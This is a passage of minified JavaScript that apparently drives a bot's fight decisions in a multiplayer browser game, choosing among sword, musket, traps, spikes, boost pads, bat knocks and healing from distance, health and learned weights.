            forcePvpBoostAtQuarter = botInFight && !botHealingNow && !botEnemyTooCloseForBoost && !enemyOnOwnTrap && !F && botCanBoostNow && J.dist >= botQuarterScreenBoostDist && botBoostReadyLong && botPathClearToTarget(J, Math.min(580, Math.max(300, J.dist - 24))) && botBoostPathSafe && botRangedBoostSafe && botBoostLaneOpen && boostComboReady,
            forcePvpBoostAtFifth = botInFight && !botHealingNow && !botEnemyTooCloseForBoost && !enemyOnOwnTrap && !F && botCanBoostNow && J.dist >= botOpenSpaceBoostDist && botBoostReadyFast && botPathClearToTarget(J, Math.min(640, Math.max(260, J.dist - 14))) && (botBoostPathSafe || botBoostSpikeRiskNow < botBoostSpikeRiskLimit + .35) && botRangedBoostSafe && (botBoostLaneOpen || botBoostLaneOpenNear),
            forceAggroBoostNow = forcePunishBoostNow || forceRunawayBoostNow || forceOpenSpaceBoost || forceOpenSpaceNearBoost || forcePvpBoostAtQuarter || forcePvpBoostAtFifth,
            forceTrapNow = canUseTrapUtility && needTrapNow && botTrapVisionOk && !forceOpenSpaceBoost && !forceOpenSpaceNearBoost && !forcePvpBoostAtQuarter && !forcePvpBoostAtFifth && !forceSpikeLearnNow && !canFreeSpike && trapDistOk && Q - botLastTrapAt > trapPlaceCooldown && ZQ >= 24 && VQ >= 24 && trapRollOk && (botFightTrapCount === 0 || trapRatioDeficit || trapExperimentMode || J.dist < trapPlaceDist + 16) && !F && !boostSpikeFocus,
            botViewScale = botViewScaleNow,
            botQuarterScreenDist = Math.max(130, Math.min(v.SCREEN_WIDTH_REF * botViewScale, v.SCREEN_HEIGHT_REF * botViewScale) / 6),
            boostComboDist = Math.max(botQuarterScreenDist - 24, Math.max(96, Math.min(128, trapPlaceDist - 72))),
            shouldBoostForDistance = J.dist >= botQuarterScreenDist,
            boostTrapBreak = botEnemyRunningAway || botTrackHoldFight || J.dist > botQuarterScreenDist + 18,
            boostCommitRoll = forceAggroBoostNow || Math.random() < Math.max(0.12, Math.min(0.52, 0.2 + bUBoostBias * 0.009 + Math.max(0, botBoostSpikeLearn) * 0.004)),
            shouldBoostChase = !botEnemyTooCloseForBoost && boostCommitRoll && (forceAggroBoostNow || canUseBoostUtility && ((!forceTrapNow && !forceSpikeLearnNow) || boostTrapBreak) && J.dist > boostComboDist + 8 && (shouldBoostForDistance || !trapRatioDeficit && !trapExperimentMode && J.dist > trapPlaceDist + 90)) && boostComboReady && (botBoostLaneOpen || botBoostLaneOpenNear),
            chaseSpikeRollChance = forceSpikeLearnNow ? Math.max(chaseSpikeChance, 0.54) : chaseSpikeChance,
            batKnockChance = Math.max(0.2, Math.min(0.86, 0.48 + bUBatBias * 0.018 + (K ? 0.12 : 0))),
            batPressureClose = J.dist < (F ? 96 : 114),
            batPressureWindow = Q < botBatKnockUntil && J.dist < 150,
            trapRangedItem = botPreferredTrapRangedItem(),
            trapRangedAvailable = !!trapRangedItem,
            trapRingModeSpike = enemyOnOwnTrap && botTrapRingLock === "spike",
            trapRingModeSword = enemyOnOwnTrap && botTrapRingLock === "sword",
            trapRingModeMix = enemyOnOwnTrap && botTrapRingLock === "mix",
            trapRingSpikeCap = enemyOnOwnTrap ? 2 : 2,
            trapRingSpikeCapReached = enemyOnOwnTrap && botFightSpikeCount >= trapRingSpikeCap,
            trapRingForceRanged = trapRingSpikeCapReached && trapRangedAvailable && J.dist > 220 && Math.random() < .45,
            trapSwordMajority = enemyOnOwnTrap && !botHealingNow && canSwordSwingNow && (J.dist < 220 || !trapRangedAvailable || Math.random() < .78),
            trapRangedPriority = enemyOnOwnTrap && !botHealingNow && trapRangedAvailable && !trapSwordMajority && (trapRingForceRanged || botTrapSniperPlan && J.dist > 195 || botFightSpikeCount >= 1 && J.dist > 225 && Math.random() < .38),
            trapRingNeedSpikeMix = trapRingModeSword && !trapRangedPriority && !trapRingSpikeCapReached && canSpikeTrapped && ZQ >= 20 && VQ >= 5 && ownSpikeNearby < 3 && J.dist > Math.min(166, trapSpikeDist - 6),
            trapRingNeedSwordMix = trapRingModeSpike && !botHealingNow && botPlaceHoldType !== "spike" && (ZQ < 20 || VQ < 5 || ownSpikeNearby >= 3),
            trapRingMixSpikeReady = trapRingModeMix && !trapRangedPriority && !trapRingSpikeCapReached && canSpikeTrapped && ZQ >= 20 && VQ >= 5 && ownSpikeNearby < 3,
            trapRingMixSwordReady = trapRingModeMix && !trapRingMixSpikeReady && !botHealingNow && botPlaceHoldType !== "spike",
            trapRingQuickBurst = enemyOnOwnTrap && !trapRangedPriority && !trapRingSpikeCapReached && canSpikeTrapped && ZQ >= 20 && VQ >= 5 && ownSpikeNearby < 2 && botFightSpikeCount < 2 && (botFightSpikeCount === 0 || Q - botLastSpikeAt > 340 && J.dist > 108),
            trapRingAbsoluteSpikeNeed = enemyOnOwnTrap && !trapRangedPriority && !trapRingSpikeCapReached && canSpikeTrapped && ZQ >= 20 && VQ >= 5 && ownSpikeNearby < 2 && (trapRingQuickBurst || botFightSpikeCount === 0 && J.dist > 118 || J.dist > 248 || J.dist > 168 && !canSwordSwingNow || botPlaceHoldType === "spike" && Q + 70 >= botPlaceHoldUntil),
            trapRingSpikeRoll = enemyOnOwnTrap && !trapRangedPriority && !trapRingSpikeCapReached && trapRingAbsoluteSpikeNeed && (botPlaceHoldType === "spike" || trapRingQuickBurst || Math.random() < .14),
            trapSniperPhase = enemyOnOwnTrap && (botTrapSniperPlan || trapRingForceRanged || trapRangedPriority) && botTrapSniperPlaced < 3 && J.dist > (trapRingForceRanged || trapRangedPriority ? 170 : 190),
            trapSniperCanPlace = trapSniperPhase && !botHealingNow && trapRangedAvailable && botCanAfford(trapRangedItem) && Q - botLastTrapSniperAt > (trapRingForceRanged || trapRangedPriority ? 240 : 340),
            trapSniperNeedMusket = enemyOnOwnTrap && (botTrapSniperPlan || trapRingForceRanged || trapRangedPriority) && (botTrapSniperPlaced > 0 || trapRangedPriority && J.dist > 230) && !botHealingNow && J.dist < 560 && J.dist > 170,
            batTrapWindow = !!(botBatTrapTarget && J.target && !F && !enemyOnOwnTrap && botBatTrapLen > 26 && botBatTrapLen < 130 && J.dist < 185),
            batTrapAlignReady = batTrapWindow && botBatTrapAlign > .72,
            shouldBatIntoTrap = !trapRangedPriority && canUseBatUtility && batTrapAlignReady && (botBatTrapAlign > .86 || Math.random() < .58),
            shouldBatKnock = !trapRangedPriority && !shouldBatIntoTrap && canUseBatUtility && !F && (batPressureClose || batPressureWindow) && (batPressureWindow || Math.random() < batKnockChance),
            trappedSwordPoke = enemyOnOwnTrap && !trapRangedPriority && !trapRingSpikeRoll && !botHealingNow && botPlaceHoldType !== "spike" && canSwordSwingNow && J.dist < Math.min(196, trapSpikeDist + 16) && Q - botLastTrapSwordAt > 160,
            botEnemyHpNow = botEnemyHpNowEarly,
            botEnemyHpDrop = J.target && J.target.id === botFightTargetId ? Math.max(0, botFightPrevEnemyHealth - botEnemyHpNow) : 0,
            botEnemyLikelyHealNow = botEnemyHoldingFoodNow || botEnemyHpNow < .52,
            botEnemyPunishWindow = !!(J.target && (botEnemyPunishBase || botEnemyNotHealingHalfSec && (botEnemyHpNow < .66 || botEnemyHpDrop > .005) || botEnemyHpNow < .44)),
            botSwordFinishHp = Math.max(.32, Math.min(.86, .53 + Math.max(0, bUSwordBias) * .015 + Math.max(0, botCombatLearn) * .009 + (botPlanMode === "finish" ? .08 : 0) + (botEnemyPunishWindow ? .1 : 0))),
            botSwordFinishChance = Math.max(.58, Math.min(.998, .84 + Math.max(0, bUSwordBias) * .018 + (botEnemyHpDrop > .01 ? .08 : 0) + (botEnemyLikelyHealNow ? .07 : 0) + (botEnemyPunishWindow ? .12 : 0) - (enemyOnOwnTrap ? .05 : 0))),
            botSwordAggroChance = Math.max(.66, Math.min(.998, .87 + Math.max(0, bUSwordBias) * .014 + Math.max(0, botCombatLearn) * .006 + (botEnemyPunishWindow ? .1 : 0) - (botEnemyHpNow > .8 ? .07 : 0) - (enemyOnOwnTrap ? .05 : 0))),
            botSwordYieldForHeal = !!(botCanHealNow && ($ || Q - botDangerLastDamageAt < 220 || Y < Math.max(.74, fightHealThreshold + .02))),
            botKeepSwordPressure = !!(J.target && (!enemyOnOwnTrap || !trapRangedPriority) && !trapRingSpikeRoll && canSwordSwingNow && !botHealingNow && !botSwordYieldForHeal && botEnemyHpNow <= botSwordFinishHp && (botEnemyPunishWindow || botEnemyLikelyHealNow || botEnemyHpDrop > .005 || J.dist < 188) && Math.random() < botSwordFinishChance),
            botSwordAggroClose = !!(J.target && (!enemyOnOwnTrap || !trapRangedPriority) && !trapRingSpikeRoll && canSwordSwingNow && !botHealingNow && !botSwordYieldForHeal && J.dist < 228 && (botEnemyPunishWindow || botEnemyLikelyHealNow || botEnemyHpDrop > .002 || botEnemyHpNow < .88 || botPlanMode === "finish") && Math.random() < botSwordAggroChance),
            trappedSwordReliable = enemyOnOwnTrap && !trapRangedPriority && !trapRingSpikeRoll && !botHealingNow && canSwordSwingNow && botPlaceHoldType !== "spike",
            botMusketAim = botMusketAimDirection(J, Q, M, N), botMusketAimX = botMusketAim.x, botMusketAimY = botMusketAim.y,
            lowHpMusketFinish = !botHealingNow && J.target && ((botEnemyHpNow <= .35 && J.dist > 165) || botEnemyPunishWindow && botEnemyNotHealingHalfSec && botEnemyHpNow <= .62 && J.dist > 205 || botEnemyNotHealingHalfSec && !canSwordSwingNow && botEnemyHpNow <= .9 && J.dist > 205) && J.dist < 680,
            midRangeMusketWindow = !botHealingNow && J.target && !enemyOnOwnTrap && !F && J.dist > 220 && J.dist < 640 && botEnemyHpNow <= .58,
            musketPathClear = midRangeMusketWindow && botPathClearToTarget(J, Math.min(620, Math.max(340, J.dist + 35))),
            musketGeneralChance = Math.max(.08, Math.min(.92, .26 + bUMusketBias * .013 + botMusketAimLearn * .01 + (botEnemyHpNow <= .5 ? .12 : 0) + (botEnemyLikelyHealNow ? .08 : 0) + (botEnemyPunishWindow && botEnemyNotHealingHalfSec ? .16 : 0) + (J.dist > 310 ? .08 : 0) - (canSwordSwingNow ? .2 : 0) + (botPlanMode === "anti_ranged" ? .08 : 0))),
            trapCircleMusketFallback = enemyOnOwnTrap && trapRangedPriority && !trapSniperCanPlace && !botHealingNow && J.dist > 205 && J.dist < 560,
            trapCircleMusketClear = trapCircleMusketFallback && botPathClearToTarget(J, Math.min(620, Math.max(320, J.dist + 28))),
            generalMusketPressure = midRangeMusketWindow && musketPathClear && Math.random() < musketGeneralChance || trapCircleMusketClear,
            postTrapSwordReady = enemyOnOwnTrap && !botHealingNow && canSwordSwingNow && botPlaceHoldType !== "spike" && Q < botPostTrapSwordUntil,
            postTrapSwordChance = Math.max(.78, Math.min(.98, .9 + bUSwordBias * .012 - Math.max(0, ownSpikeNearby - 1) * .05)),
            postTrapSwordMostly = postTrapSwordReady && !trapRangedPriority && !trapRingSpikeRoll && (ZQ < 20 || VQ < 5 || ownSpikeNearby >= 2 || Math.random() < postTrapSwordChance);
        if (botTrainFightLock && botTrainEase > 0.01) {
            let T = botTrainEase;
            if (Math.random() < .68 * T) forceAggroBoostNow = !1;
            if (Math.random() < .62 * T) shouldBoostChase = !1;
            if (Math.random() < .58 * T) generalMusketPressure = !1;
            if (Math.random() < .46 * T) forceTrapNow = !1;
            if (Math.random() < .44 * T) canGeneralPvpSpike = !1
        }
        let botMinimaxPick = botMinimaxChooseAction({
            trainLevel: botTrainLevelNow,
            selfHp: Y,
            enemyHp: botEnemyHpNow,
            dist: J.dist,
            target: J.target,
            botTrapPressure: (botTrapBlockingSelf ? .62 : 0) + Math.max(0, botDangerLearn * .011),
            enemyTrapPressure: enemyOnOwnTrap ? .64 : F ? .34 : 0,
            momentum: botFightOutcomeEma + botNNSignedNorm(botContinuousDamageLearn, 90) * .42,
            pressure: botNNSignedNorm(botContinuousDamageAccum * 2.1 + botContinuousDamageStreak * .04, 1),
            context: bU,
            style: enemyStyleKey,
            plan: botPlanMode,
            nnActions: bUNN && bUNN.actions ? bUNN.actions : Object.create(null),
            can: {
                sword: canSwordSwingNow,
                trap: canUseTrapUtility && trapDistOk && !enemyOnOwnTrap && ZQ >= 24 && VQ >= 24 && (!botTrainFightLock || botTrainLevelNow > .22 || Math.random() < .28),
                spike: canUseSpikeUtility && (canSpikeTrapped || canSpikeChase) && ZQ >= 20 && VQ >= 5 && (!botTrainFightLock || botTrainLevelNow > .2 || Math.random() < .24),
                boost: (canUseBoostUtility || shouldBoostChase || forceAggroBoostNow) && botCanBoostNow && !botEnemyTooCloseForBoost && (!botTrainFightLock || botTrainLevelNow > .46),
                bat: canUseBatUtility,
                musket: !botHealingNow && J.dist > 145 && (!botTrainFightLock || botTrainLevelNow > .3 || J.dist > 320),
                heal: botCanHealNow,
                food: botCanHealNow,
                evade: !botHealingNow
            }
        });
        botMinimaxRememberDecision(botMinimaxPick, Q);
        if (!botBodyguardActive && botMinimaxPick && botMinimaxPick.action) {
            let botMMAction = botNormalizeFightAction(botMinimaxPick.action);
            if (botMMAction === "heal" || botMMAction === "food") if (botCanHealNow) {
                botForceHealUntil = Math.max(botForceHealUntil, Q + (Y < .44 ? 1200 : Y < .62 ? 980 : 760));
                if (!botHoldingFood) {
                    botPlaceHoldType = "", botPlaceHoldUntil = 0;
                    botSelectItem(botPreferredFoodItem(Y, botInFight, botRecentDanger || Q < botForceHealUntil));
                    e6(sY.KeyQ);
                    botHoldingFood = !!(A.item && A.item.isFood)
                }
                botHealingNow = !!(botCanHealNow && (botMustHealFull || botHoldingFood))
            } else if (botMMAction === "boost") forceAggroBoostNow = !0, shouldBoostChase = !0;
            else if (botMMAction === "trap") needTrapNow = !0, forceTrapNow = !!(canUseTrapUtility && trapDistOk && !enemyOnOwnTrap && ZQ >= 24 && VQ >= 24);
            else if (botMMAction === "spike") {
                needSpikeNow = !0;
                if (!canFreeSpike && canUseSpikeUtility && canSpikeChase && !enemyOnOwnTrap && !boostSpikeFocus) canGeneralPvpSpike = !0
            } else if (botMMAction === "musket") generalMusketPressure = !0;
            else if (botMMAction === "bat") {
                if (!shouldBatIntoTrap && canUseBatUtility && batTrapAlignReady) shouldBatIntoTrap = !0;
                if (!shouldBatIntoTrap && canUseBatUtility) shouldBatKnock = !0
            } else if (botMMAction === "sword") botKeepSwordPressure = !0;
            else if (botMMAction === "evade") forceAggroBoostNow = !1, shouldBoostChase = !1, botKeepSwordPressure = !1
        }
        if (botBodyguardActive) {
            canUseBoostUtility = !1;
            forceRunawayBoostNow = !1;
            forcePunishBoostNow = !1;
            forceOpenSpaceBoost = !1;
            forceOpenSpaceNearBoost = !1;
            forcePvpBoostAtQuarter = !1;
            forcePvpBoostAtFifth = !1;
            forceAggroBoostNow = !1;
            shouldBoostChase = !1
        }
        if (!enemyOnOwnTrap && Q >= botPostTrapSwordUntil) botPostTrapSwordUntil = 0;
        if (forceAggroBoostNow) {
            botFightAction = "boost";
            let T = botLeadDirection(J, Q, !0),
                D = J.target ? botNormalizeVec(J.target.x - A.x, J.target.y - A.y, T.x, T.y) : botNormalizeVec(T.x, T.y, J.nx, J.ny),
                C = botBoostFrontDirection(J, D.x, D.y);
            botBoostAimLock = !0, botBoostAimX = C.x, botBoostAimY = C.y;
            if (botPlaceHoldType !== "boost") botPlaceHoldType = "boost", botPlaceHoldUntil = Q + 140, y7(Math.atan2(botBoostAimY, botBoostAimX)), botSelectBoostSlot(botBoostItemName); else if (J.dist < botBoostMinDist) botPlaceHoldType = "", botPlaceHoldUntil = 0; else if (Q < botPlaceHoldUntil) y7(Math.atan2(botBoostAimY, botBoostAimX)), botSelectBoostSlot(botBoostItemName); else {
                let E = Math.max(560, Math.min(1100, Math.floor((J.dist - boostComboDist) * 2.6))), u = C.x, I = C.y;
                if (!forcePvpBoostAtQuarter && !forcePvpBoostAtFifth && !forceOpenSpaceBoost && !forceOpenSpaceNearBoost) {
                    let P = botBoostSpikeRisk(u, I, Math.min(620, Math.max(300, J.dist + 90)));
                    if (P > botBoostSpikeRiskLimit + .35) {
                        let X = botPathfindDirection(u, I, M, N), U = botNormalizeVec(X.x, X.y, u, I);
                        u = U.x, I = U.y
                    }
                }
                if (!cQ) botSetAutoAttack(!0), botBoostTempAutoAttack = !0;
                botBoostAimX = u, botBoostAimY = I, y7(Math.atan2(I, u)), botSelectBoostSlot(botBoostItemName), l.Space = !0, botRecordBoostUse(Q), botBoostRideUntil = Q + E, botBoostRideX = u, botBoostRideY = I, botBoostPadX = A.x + u * 94, botBoostPadY = A.y + I * 94, botBoostPadUntil = Q + 520, botBoostSpikeEvalUntil = Q + 980, botBoostSpikeEvalStartHealth = A.health || 1, botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit3)
            }
        } else if (lowHpMusketFinish) {
            botFightAction = "musket", botPlaceHoldType = "", botPlaceHoldUntil = 0, y7(Math.atan2(botMusketAimY, botMusketAimX)), e6(sY.Digit4);
            if (!botSelectItem(botPreferredMusketItem())) {
                botFightAction = "sword", e6(sY.Digit2), botSelectPreferredSword();
                if (canSwordSwingNow) l.Space = !0
            } else if (J.dist < 600) l.Space = !0, botRecordMusketShot(Q, J, bU);
        } else if (botSwordAggroClose) {
            botFightAction = "sword", botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit2), botSelectPreferredSword(), l.Space = !0;
        } else if (generalMusketPressure) {
            botFightAction = "musket", botPlaceHoldType = "", botPlaceHoldUntil = 0, y7(Math.atan2(botMusketAimY, botMusketAimX)), e6(sY.Digit4);
            if (!botSelectItem(botPreferredMusketItem())) {
                botFightAction = "sword", e6(sY.Digit2), botSelectPreferredSword();
                if (canSwordSwingNow) l.Space = !0
            } else if (J.dist > 205 && J.dist < 620) l.Space = !0, botRecordMusketShot(Q, J, bU);
        } else if (botKeepSwordPressure) {
            botFightAction = "sword", botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit2), botSelectPreferredSword(), l.Space = !0;
        } else if (trappedSwordReliable) {
            botFightAction = "sword", botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit2), botSelectPreferredSword(), l.Space = !0, botLastTrapSwordAt = Q;
        } else if (shouldBatIntoTrap) {
            botFightAction = "bat", botPlaceHoldType = "", botPlaceHoldUntil = 0;
            if (J.target) {
                let T = J.target.x + botBatTrapNx * 26 - A.x, D = J.target.y + botBatTrapNy * 26 - A.y, C = Math.hypot(T, D) || 1;
                M = T / C, N = D / C
            }
            botSelectBatKnock(), l.Space = !0, botLastBatAt = Q, botBatKnockUntil = Q + 220;
        } else if (shouldBatKnock) {
            botFightAction = "bat", botPlaceHoldType = "", botPlaceHoldUntil = 0, botSelectBatKnock(), l.Space = !0, botLastBatAt = Q, botBatKnockUntil = Q + 180;
        } else if (trapSniperCanPlace) {
            let T = trapRangedItem || "Sniper";
            botFightAction = T === "Cannon" ? "cannon" : T === "Gunner" ? "gunner" : "sniper";
            if (botPlaceHoldType !== "sniper") botPlaceHoldType = "sniper", botPlaceHoldUntil = Q + 190, e6(sY.Digit0), botSelectItem(T); else if (Q >= botPlaceHoldUntil) {
                y7(Math.atan2(N, M)), e6(sY.Digit0), botSelectItem(T), l.Space = !0, botLastTrapSniperAt = Q, botTrapSniperPlaced = Math.min(3, botTrapSniperPlaced + 1), botPlaceHoldType = "", botPlaceHoldUntil = 0
            }
        } else if (trapSniperNeedMusket) {
            if (canSwordSwingNow || J.dist < 245) {
                botFightAction = "sword", botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit2), botSelectPreferredSword(), l.Space = !0, botLastTrapSwordAt = Q
            } else {
                botFightAction = "musket", botPlaceHoldType = "", botPlaceHoldUntil = 0, y7(Math.atan2(botMusketAimY, botMusketAimX)), e6(sY.Digit4);
                let T = botSelectItem(botPreferredMusketItem());
                if (T && J.dist < 460) l.Space = !0, botRecordMusketShot(Q, J, bU)
            }
        } else if (trappedSwordPoke) {
            botFightAction = "sword", botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit2), botSelectPreferredSword(), l.Space = !0, botLastTrapSwordAt = Q;
        } else if (postTrapSwordMostly) {
            botFightAction = "sword", botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit2), botSelectPreferredSword(), l.Space = !0;
        } else if (forceTrapNow) {
            botFightAction = "trap";
            if (botPlaceHoldType !== "trap") botPlaceHoldType = "trap", botPlaceHoldUntil = Q + 280, botSelectTrapSlot(botTrapItemName); else if (Q >= botPlaceHoldUntil) {
                botSelectTrapSlot(botTrapItemName), l.Space = !0, botLastTrapAt = Q, botOwnTraps.push({x: A.x, y: A.y, until: Q + 180000}), botPlaceHoldType = "", botPlaceHoldUntil = 0, botFightTrapCount++;
                if (J.target && J.target.id !== void 0) botTrapEvalTargetId = J.target.id, botTrapEvalTargetHealth = J.target.health || 1, botTrapEvalUntil = Q + 1600, botTrapEvalContext = bU + "|vision:" + (botVisionLock ? "1" : "0")
            }
        } else if (shouldBoostChase) {
            botFightAction = "boost";
            let T = botLeadDirection(J, Q, !0),
                D = J.target ? botNormalizeVec(J.target.x - A.x, J.target.y - A.y, T.x, T.y) : botNormalizeVec(T.x, T.y, J.nx, J.ny),
                C = forcePvpBoostAtQuarter || forcePvpBoostAtFifth ? D : botNormalizeVec(D.x * .82 + T.x * .18, D.y * .82 + T.y * .18, D.x, D.y);
            C = botBoostFrontDirection(J, C.x, C.y);
            botBoostAimLock = !0, botBoostAimX = C.x, botBoostAimY = C.y;
            if (botPlaceHoldType !== "boost") botPlaceHoldType = "boost", botPlaceHoldUntil = Q + 140, y7(Math.atan2(botBoostAimY, botBoostAimX)), botSelectBoostSlot(botBoostItemName); else if (J.dist < botBoostMinDist) botPlaceHoldType = "", botPlaceHoldUntil = 0; else if (Q >= botPlaceHoldUntil) {
                let E = Math.max(560, Math.min(1100, Math.floor((J.dist - boostComboDist) * 2.6))), u = C.x, I = C.y;
                if (!forcePvpBoostAtQuarter && !forcePvpBoostAtFifth && !forceOpenSpaceBoost && !forceOpenSpaceNearBoost) {
                    let P = botBoostSpikeRisk(u, I, Math.min(620, Math.max(300, J.dist + 90)));
                    if (P > botBoostSpikeRiskLimit + .35) {
                        let X = botPathfindDirection(u, I, M, N), U = botNormalizeVec(X.x, X.y, u, I);
                        u = U.x, I = U.y
                    }
                }
                if (!cQ) botSetAutoAttack(!0), botBoostTempAutoAttack = !0;
                botBoostAimX = u, botBoostAimY = I, y7(Math.atan2(I, u)), botSelectBoostSlot(botBoostItemName), l.Space = !0, botRecordBoostUse(Q), botBoostRideUntil = Q + E, botBoostRideX = u, botBoostRideY = I, botBoostPadX = A.x + u * 94, botBoostPadY = A.y + I * 94, botBoostPadUntil = Q + 520, botBoostSpikeEvalUntil = Q + 980, botBoostSpikeEvalStartHealth = A.health || 1, botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit3)
            }
        } else if (canFreeSpike) {
            botFightAction = "spike";
            if (botPlaceHoldType !== "spike") botPlaceHoldType = "spike", botPlaceHoldUntil = Q + 270, botSelectSpikeSlot(botSpikeItemName); else if (Q >= botPlaceHoldUntil) {
                botSelectSpikeSlot(botSpikeItemName), l.Space = !0, botLastSpikeAt = Q, botPlaceHoldType = "", botPlaceHoldUntil = 0, botMarkOwnSpike(Q), botFightSpikeCount++;
                if (J.target && J.target.id !== void 0) botSpikeEvalTargetId = J.target.id, botSpikeEvalTargetHealth = J.target.health || 1, botSpikeEvalUntil = Q + 700, botSpikeEvalContext = bU + "|vision:" + (botVisionLock ? "1" : "0")
            }
        } else if (canGeneralPvpSpike) {
            botFightAction = "spike", botFightLearnContext = generalSpikeContext;
            if (botPlaceHoldType !== "spike") botPlaceHoldType = "spike", botPlaceHoldUntil = Q + 290, botSelectSpikeSlot(botSpikeItemName); else if (Q >= botPlaceHoldUntil) {
                botSelectSpikeSlot(botSpikeItemName), l.Space = !0, botLastSpikeAt = Q, botPlaceHoldType = "", botPlaceHoldUntil = 0, botMarkOwnSpike(Q), botFightSpikeCount++;
                if (J.target && J.target.id !== void 0) botSpikeEvalTargetId = J.target.id, botSpikeEvalTargetHealth = J.target.health || 1, botSpikeEvalUntil = Q + 760, botSpikeEvalContext = generalSpikeContext + "|vision:" + (botVisionLock ? "1" : "0")
            }
        } else if (canUseSpikeUtility && enemyTrapReadyForSpike && canSpikeTrapped && botSpikeVisionOk) {
            botFightAction = "spike";
            let botTrapSpikeCooldown = enemyOnOwnTrap ? 480 : 320;
            let botWantTrapSpikeNow = enemyOnOwnTrap ? !trapRingSpikeCapReached && trapRingSpikeRoll && ownSpikeNearby < 2 : enemyTrapReadyForSpike && Math.random() < trapSpikeChance;
            if (enemyTrapReadyForSpike && J.dist < trapSpikeDist && botWantTrapSpikeNow && canSpikeTrapped && Q - botLastSpikeAt > botTrapSpikeCooldown && ZQ >= 20 && VQ >= 5 && (!enemyOnOwnTrap || ownSpikeNearby < 2 && !trapRingSpikeCapReached)) {
                if (botPlaceHoldType !== "spike") botPlaceHoldType = "spike", botPlaceHoldUntil = Q + 300, botSelectSpikeSlot(botSpikeItemName); else if (Q >= botPlaceHoldUntil) {
                    let T = [-1.6, 1.6, -1.3, 1.3, -1.9, 1.9], D = T[botTrapSpikeStep % T.length],
                        C = W0 ? W0.x : J.target ? J.target.x : A.x + M * 80, E = W0 ? W0.y : J.target ? J.target.y : A.y + N * 80,
                        u = J.target ? J.target.x - C : M, I = J.target ? J.target.y - E : N, P = Math.hypot(u, I) || 1, X = u / P,
                        U = I / P;
                    if (P < 8) {
                        let L = A.x - C, O = A.y - E, b0 = Math.hypot(L, O) || 1;
                        X = L / b0, U = O / b0
                    }
                    let L = Math.atan2(U, X) + D, O = W0 ? 80 : 94, b0 = C + Math.cos(L) * O, b1 = E + Math.sin(L) * O;
                    botTrapSpikeStep++, y7(Math.atan2(b1 - A.y, b0 - A.x)), botSelectSpikeSlot(botSpikeItemName), l.Space = !0, botLastSpikeAt = Q, botPlaceHoldType = "", botPlaceHoldUntil = 0, botMarkOwnSpike(Q), botFightSpikeCount++;
                    if (enemyOnOwnTrap) botPostTrapSwordUntil = Math.max(botPostTrapSwordUntil, Q + 620);
                    botSaveSpikeMemory();
                    if (J.target && J.target.id !== void 0) botSpikeEvalTargetId = J.target.id, botSpikeEvalTargetHealth = J.target.health || 1, botSpikeEvalUntil = Q + 700, botSpikeEvalContext = (enemyOnOwnTrap ? botTrapRingContext : bU) + "|vision:" + (botVisionLock ? "1" : "0")
                }
            } else {
                if (botPlaceHoldType === "spike") botPlaceHoldType = "", botPlaceHoldUntil = 0;
                if (enemyOnOwnTrap) botPostTrapSwordUntil = Math.max(botPostTrapSwordUntil, Q + 900);
                if (!W) l.Space = !0
            }
        } else if (needTrapNow && !boostSpikeFocus && canUseTrapUtility && !forceSpikeLearnNow && trapDistOk && Q - botLastTrapAt > trapPlaceCooldown && ZQ >= 24 && VQ >= 24 && trapRollOk && (!F || trapAllowWhenEnemyNearTrap)) {
            botFightAction = "trap";
            if (botPlaceHoldType !== "trap") botPlaceHoldType = "trap", botPlaceHoldUntil = Q + 260, botSelectTrapSlot(botTrapItemName); else if (Q >= botPlaceHoldUntil) {
                botSelectTrapSlot(botTrapItemName), l.Space = !0, botLastTrapAt = Q, botOwnTraps.push({x: A.x, y: A.y, until: Q + 180000}), botPlaceHoldType = "", botPlaceHoldUntil = 0, botFightTrapCount++;
                if (J.target && J.target.id !== void 0) botTrapEvalTargetId = J.target.id, botTrapEvalTargetHealth = J.target.health || 1, botTrapEvalUntil = Q + 1600, botTrapEvalContext = bU + "|vision:" + (botVisionLock ? "1" : "0")
            }
        } else if (needSpikeNow && !blockChaseSpikeForTrap && canUseSpikeUtility && J.dist < chaseSpikeDist && Math.random() < chaseSpikeRollChance && canSpikeChase && ZQ >= 20 && VQ >= 5) {
            botFightAction = "spike";
            if (botPlaceHoldType !== "spike") botPlaceHoldType = "spike", botPlaceHoldUntil = Q + 300, botSelectSpikeSlot(botSpikeItemName); else if (Q >= botPlaceHoldUntil) {
                botSelectSpikeSlot(botSpikeItemName), l.Space = !0, botLastSpikeAt = Q, botPlaceHoldType = "", botPlaceHoldUntil = 0, botMarkOwnSpike(Q), botFightSpikeCount++;
                if (J.target && J.target.id !== void 0) botSpikeEvalTargetId = J.target.id, botSpikeEvalTargetHealth = J.target.health || 1, botSpikeEvalUntil = Q + 700, botSpikeEvalContext = bU + "|vision:" + (botVisionLock ? "1" : "0")
            }
        }
        else if (!canUseTrapUtility && !canUseSpikeUtility && !canUseBoostUtility && !canUseBatUtility) {
        } else {
            botPlaceHoldType = "", botPlaceHoldUntil = 0;
            if (canSwordSwingNow) l.Space = !0
        }
        if (botHoldingFood && !botHealingNow && !botKeepSwordPressure && !botSwordAggroClose) botFightAction = "food";
        else if (botHealingNow) botFightAction = "heal";
        else if (Q < botBoostRideUntil) botFightAction = "boost";
        if (botFightAction !== "spike" && botFightLearnContext !== bU) botFightLearnContext = bU;
        if (botFightAction === "sword" && !botHealingNow && canSwordSwingNow) l.Space = !0;
        if (botMultiThreatActive && !botHealingNow && botClosestThreatDist < 250) l.Space = !0;
        if (!botBoostAimLock && (Q < botBoostRideUntil || botPlaceHoldType === "boost")) botBoostAimLock = !0, botBoostAimX = Q < botBoostRideUntil ? botBoostRideX : M, botBoostAimY = Q < botBoostRideUntil ? botBoostRideY : N;
        let R = M, S = N, botBoostPadLockMove = !1, botMovePrefX = M, botMovePrefY = N;
        let botSetupBatTrapAngle = !!(botBatTrapTarget && J.target && !F && !enemyOnOwnTrap && !botHealingNow && botBatTrapLen > 26 && botBatTrapLen < 145 && botBatTrapAlign < .68 && botPlaceHoldType === "" && Q >= botBoostRideUntil);
        if (botSetupBatTrapAngle) {
